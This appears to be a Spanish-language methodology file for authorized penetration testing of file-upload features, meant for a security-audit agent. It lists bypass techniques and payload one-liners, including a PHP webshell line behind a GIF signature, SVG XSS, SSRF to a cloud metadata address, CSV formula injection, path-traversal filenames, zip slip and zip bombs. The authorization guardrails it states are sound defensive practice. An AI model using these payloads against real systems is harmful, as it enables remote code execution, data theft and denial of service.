# Skill: File Upload Attacks

**Categoría:** input-validation, web
**Metodología base:** OWASP WSTG-BUSL/Upload, OWASP File Upload Cheat Sheet, CWE-434, CWE-22, CWE-616
**Cuándo activar:** cuando el target expone cualquier subida de archivos — avatares, adjuntos, import de CSV/XML, "subí tu documento", endpoints multipart/form-data, o URLs pre-firmadas hacia S3/GCS/Blob

---

## Por qué importa

La subida de archivos es uno de los pocos vectores que cruza directamente de "input del usuario" a "archivo en el servidor". Si la validación falla, el impacto escala rápido: de XSS almacenado (SVG/HTML) a RCE (webshell), pasando por SSRF, XXE, path traversal y DoS. AuditForge captura el `multipart/form-data` real vía el proxy MITM, así que podés analizar exactamente qué valida el backend (extensión, Content-Type, magic bytes, tamaño) sin instrumentar la app.

---

## Protocolo

### Fase 0 — Reconocimiento del flujo de subida (pasivo, vía proxy)

```
Con proxy.history.search y proxy.request.get, mapeá:
  - ¿Dónde se almacena? ¿Ruta web servible (/uploads/) o storage aislado (S3 privado)?
  - ¿El nombre de archivo se preserva, se renombra, o se hashea?
  - ¿La validación es client-side (JS) o server-side? (la client-side NO cuenta)
  - ¿Hay una URL pre-firmada? → la validación del backend puede estar ausente (subida directa al bucket)
  - ¿El archivo subido es accesible luego por URL predecible/enumerable?
  - ¿Qué campos viajan: filename, Content-Type del part, tamaño declarado?
```

### Fase 1 — Extension Bypass (CWE-434)

```
Cuando hay allowlist/blocklist por extensión:
  - Doble extensión:        shell.php.jpg / shell.jpg.php
  - Extensiones alternativas ejecutables (PHP): .php3 .php4 .php5 .php7 .phtml .pht .phar
  - Otras stacks: .asp .aspx .ashx .asmx / .jsp .jspx / .cgi .pl
  - Mayúsculas/mezcla:      shell.PhP / shell.AsP (filtro case-sensitive)
  - Caracteres de relleno:  shell.php%00.jpg (null byte), shell.php.... , shell.php%20 , shell.php::$DATA (NTFS)
  - Sin extensión + archivo de config que cambia el handler:
      .htaccess → AddType application/x-httpd-php .jpg  (Apache)
      web.config con handler de ASP                       (IIS)
  - Servir desde una ruta donde el motor interpreta igual (revisar mapeo del server)
```

### Fase 2 — Content-Type & Magic Byte Spoofing

```
1. MIME spoofing (Content-Type del part multipart):
   - Declarar image/png o image/jpeg aunque el contenido sea un script
   - Si el backend confía SOLO en el header del part → bypass

2. Magic bytes / file signature:
   - Prependear una firma válida y luego el payload:
       GIF89a;<?php system($_GET['c']); ?>
       \x89PNG\r\n... + payload tras los chunks
       %PDF-1.4 ... + payload
   - Útil cuando el backend usa getimagesize()/finfo pero igual sirve el archivo como código

3. Polyglots:
   - GIFAR (GIF + JAR), PDF+JS, imagen válida que también es PHP/HTML válido
   - Pasan validadores de imagen y aún ejecutan en el contexto correcto
```

### Fase 3 — Contenido malicioso según el sink

```
- SVG → XSS almacenado (CWE-79): <svg><script>...</script></svg>; o XXE/SSRF vía <image href="http://169.254.169.254/...">
- HTML/.htm subido y servido en el mismo origen → XSS almacenado, robo de sesión
- XML / DOCX / XLSX / SVG → XXE (CWE-611): entidades externas, file:// , http:// (SSRF)
- CSV → CSV/Formula injection (CWE-1236): =cmd|'/c calc'!A1 (impacto en quien abra el export)
- Imagen procesada por ImageMagick/GraphicsMagick → ImageTragick (CVE-2016-3714) RCE/SSRF
- PostScript/EPS vía Ghostscript → RCE conocido
- Archivos parseados por libs vulnerables → correlacionar con supply-chain-triage
```

### Fase 4 — Path & Storage Attacks

```
1. Path traversal en filename (CWE-22):
   - filename="../../../../var/www/html/shell.php"
   - filename="..\..\..\windows\system32\..." (Windows)
   - Sobrescribir archivos críticos: .htaccess, index.php, config, claves SSH

2. Archive extraction (Zip Slip / Tar Slip):
   - Entradas con ../ que escapan del directorio de extracción
   - Symlinks dentro del zip → leer/escribir fuera del sandbox

3. Pre-signed URL / subida directa a la nube:
   - ¿El backend valida ANTES de emitir la URL, o el cliente sube directo?
   - Manipular key/path en la política firmada → escribir en otra ubicación del bucket
   - Content-Type no forzado por la política → subir HTML servible
```

### Fase 5 — Race Conditions & DoS

```
1. TOCTOU (CWE-367): subir → acceder durante la ventana antes de que el AV/validador lo borre
   - Single-packet / requests concurrentes para ganar la carrera (ver param-discovery-fuzz)

2. Denial of Service:
   - Zip bomb (42.zip), descompresión exponencial
   - Pixel flood / decompression bomb en imágenes (dimensiones enormes)
   - Sin límite de tamaño/cantidad → agotar disco o memoria
   - Nombre o cantidad de archivos sin límite → agotar inodes
```

### Fase 6 — Output

```markdown
## File Upload Attacks — [Target]

### Flujo y controles observados
[dónde se almacena, qué valida el backend, client vs server-side, URL resultante]

### Extension / MIME / Magic byte bypass
[qué validación se evade y con qué técnica, con evidencia del request capturado]

### Contenido malicioso viable
[SVG-XSS / XXE / ImageTragick / CSV injection según el sink, mapeado a CWE]

### Path & Storage
[traversal, zip slip, abuso de URL pre-firmada]

### Race / DoS
[TOCTOU, bombas, ausencia de límites]

### Vectores para validación autorizada
[priorizados por impacto — RCE > XXE/SSRF > XSS almacenado > DoS — para delegar a security-web]
```

---

## Guardrails

- ⚠️ NO subir webshells funcionales ni payloads de RCE contra producción sin autorización explícita y un entorno acordado.
- ⚠️ NO ejecutar zip bombs ni pixel floods contra infraestructura del target (es un DoS real).
- ⚠️ Usá archivos de prueba inertes (un PHP que solo hace `phpinfo()` o imprime una cadena única) para demostrar ejecución, nunca un shell interactivo.
- ✅ Priorizá el análisis del `multipart/form-data` capturado por el proxy para inferir la validación.
- ✅ Documentá los vectores como `suspected` con la evidencia del request hasta su validación autorizada.

## Anti-patterns

- ❌ Confiar en que "valida la extensión" sin probar doble extensión, mayúsculas y extensiones alternativas.
- ❌ Asumir que validar el Content-Type del part es suficiente — lo controla el cliente.
- ❌ Olvidar el SVG: es el vector de XSS almacenado más subestimado en uploads de "imágenes".
- ❌ Ignorar las URLs pre-firmadas — la validación del backend suele desaparecer ahí.
- ❌ Reportar "permite subir .php" sin confirmar que la ruta es servible y el motor lo interpreta.
- ❌ Tratar la subida de archivos como un problema de un solo CWE — el impacto depende del sink (RCE/XXE/XSS/DoS).
